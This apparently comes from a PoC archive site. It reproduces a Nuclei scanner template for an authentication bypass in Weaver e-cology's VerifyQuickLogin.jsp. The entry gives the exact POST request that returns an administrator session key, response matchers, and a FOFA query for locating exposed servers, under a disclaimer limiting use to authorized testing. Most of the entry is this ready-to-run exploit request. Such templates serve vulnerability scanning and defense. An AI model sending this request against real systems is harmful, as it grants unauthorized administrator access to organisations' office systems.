---
title: 'ecology-verifyquicklogin-auth-bypass: Weaver e-cology verifyquicklogin.jsp - Auth Bypass'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology-verifyquicklogin-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Q3JFmTzyfw5weaAihJlpHH71gtvlVWE7DwyUNcijYCuy5VDv23Rzq2ZDhrkZtOIig7wRPsANCFIqA-Fxe93_2rhQkRI8Dvj4vnZMSRAigApijeJTuwrtsQ
references:
- https://github.com/0day404/vulnerability-poc
- https://rivers.chaitin.cn/blog/cq94fkh0lnechd2438c0
- https://360.net/about/news/article64d1b7de89b820001f90acd8
- https://git.cntytz.com/ztra/ecology/blob/master/mobile/plugin/VerifyQuickLogin.jsp
- https://www.cnblogs.com/haidragon/p/16851987.html
- https://cn-sec.com/archives/1222333.html
- https://github.com/J1ezds/Vulnerability-Wiki-page
---

# ecology-verifyquicklogin-auth-bypass: Weaver e-cology verifyquicklogin.jsp - Auth Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q3JFmTzyfw5weaAihJlpHH71gtvlVWE7DwyUNcijYCuy5VDv23Rzq2ZDhrkZtOIig7wRPsANCFIqA-Fxe93_2rhQkRI8Dvj4vnZMSRAigApijeJTuwrtsQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary administrator login vulnerability in the Panwei OA E-Cology VerifyQuickLogin.jsp file. An attacker can obtain the administrator Session by sending a special request package.

## PoC

```yaml
id: ecology-verifyquicklogin-auth-bypass

info:
  name: Weaver e-cology verifyquicklogin.jsp - Auth Bypass
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary administrator login vulnerability in the Panwei OA E-Cology VerifyQuickLogin.jsp file. An attacker can obtain the administrator Session by sending a special request package.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20VerifyQuickLogin.jsp%20%E4%BB%BB%E6%84%8F%E7%AE%A1%E7%90%86%E5%91%98%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: weaver
    product: e-cology
    fofa-query: app="泛微-协同办公OA"
  tags: ecology,weaver,oa,auth-bypass,vuln

http:
  - raw:
      - |
        POST /mobile/plugin/VerifyQuickLogin.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        identifier=1&language=1&ipaddress=x.x.x.x

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "\"sessionkey\":"
          - "\"message\":"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100dfcfd1a9579e4274ca54040be141d5bca04a568f1e15fd8c65d95a98ece043ab022040757437d1e0a4bbbd138c1c6a45688abc9357d85a61234220e2aafa7a9ed059:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-verifyquicklogin-auth-bypass-weaver-e-cology-verifyquicklogin-jsp-auth-bypass.yaml`](../../pocs/2025/2025_ecology-verifyquicklogin-auth-bypass-weaver-e-cology-verifyquicklogin-jsp-auth-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology-verifyquicklogin-auth-bypass.yaml
- https://github.com/0day404/vulnerability-poc
- https://rivers.chaitin.cn/blog/cq94fkh0lnechd2438c0
- https://360.net/about/news/article64d1b7de89b820001f90acd8
- https://git.cntytz.com/ztra/ecology/blob/master/mobile/plugin/VerifyQuickLogin.jsp
- https://www.cnblogs.com/haidragon/p/16851987.html
- https://cn-sec.com/archives/1222333.html
- https://github.com/J1ezds/Vulnerability-Wiki-page
